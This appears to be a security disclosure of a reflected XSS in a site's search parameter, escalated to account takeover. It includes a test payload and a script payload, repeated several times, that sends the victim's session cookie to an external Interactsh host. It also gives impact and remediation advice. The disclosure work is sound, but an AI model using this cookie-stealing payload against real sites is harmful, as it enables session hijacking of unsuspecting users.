## Reflected XSS to Account Takeover

## Description
The application at `https://pixeleet.pwnedbox.site` is vulnerable to Reflected Cross-Site Scripting (XSS) through the `search` parameter. An attacker can inject JavaScript through a crafted search query, execute it in a victim's browser, and extract the victim's PHP session cookie using an external Interactsh endpoint. The captured session was subsequently used to access an authenticated account.

**Affected URL:** https://pixeleet.pwnedbox.site/index.php  
**Affected Parameter:** `search`  
**Vulnerability Type:** Reflected XSS leading to Session Hijacking / Account Takeover

## Steps to Reproduce
1. Open `https://pixeleet.pwnedbox.site/`.
2. Enter a test payload in the search field:

   ```html
   hakama'"><Script>prompt(1)</Script>
   ```

3. Submit the search query and observe the JavaScript prompt, confirming reflected script execution.
4. Use the following payload with your controlled Interactsh endpoint to test session-cookie exfiltration:

   ```html
   '"><script>document.write(`<img src=https://mjgommiyesawunhvpbmytynla6pezqlmg.oast.fun/${document.cookie}>`)</script>
   ```

5. Open the crafted URL in the victim's browser/session.
6. Monitor the Interactsh endpoint for the incoming HTTP request containing the cookie data.
7. Use the captured PHPSESSID in an authorized test session to verify whether the authenticated account can be accessed.

## POC (Proof of Concept)
**Affected Domain:** https://pixeleet.pwnedbox.site/

**Vulnerable Parameter:** `search`

**Reflected XSS Test Payload:**
```html
hakama'"><Script>prompt(1)</Script>
```

**Cookie Exfiltration Payload:**
```html
'"><script>document.write(`<img src=https://mjgommiyesawunhvpbmytynla6pezqlmg.oast.fun/${document.cookie}>`)</script>
```

**Request Parameter:**
```http
search='"><script>document.write(`<img src=https://mjgommiyesawunhvpbmytynla6pezqlmg.oast.fun/${document.cookie}>`)</script>
```

**Observed Result:**

The search parameter reflected the supplied input and executed the injected JavaScript, displaying a browser prompt. The cookie-exfiltration payload subsequently generated an HTTP request to the controlled Interactsh endpoint. The received request contained the victim's `PHPSESSID` value in its URL path.

The captured session identifier was then used to access the authenticated Pixeleet profile, demonstrating that the vulnerability could lead to session hijacking and account takeover.

**Screenshot:**
<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/be807279-312b-4ea4-b800-94a4380e4177" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/e476d7b0-0a6f-4b00-af3c-c31515c971fc" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/4b14eaf1-dc4f-4327-97fe-223c8ddbd643" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/e37a82d6-2b08-44fd-98ae-41a21d81f223" />  

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/e68fbe88-9804-4930-b11a-70cf3c1d74cd" />

## Impact
An attacker could exploit this vulnerability by sending a specially crafted search URL to a victim. If the victim opens the URL while authenticated, injected JavaScript can execute in the context of the application and expose accessible session-cookie data.

Successful exploitation may result in:
- Theft of the victim's PHP session identifier.
- Session hijacking and unauthorized access to the victim's account.
- Exposure of account information and user data.
- Unauthorized actions performed with the victim's authenticated session.

## Remediation
1. Apply context-aware output encoding to all user-controlled search input before displaying it in the response.
2. Avoid inserting untrusted input into HTML using unsafe methods such as `innerHTML`.
3. Implement strict server-side input validation and appropriate sanitization.
4. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes to reduce cookie theft and cross-site request risks.
5. Deploy a restrictive Content Security Policy (CSP) to limit the execution of injected scripts.
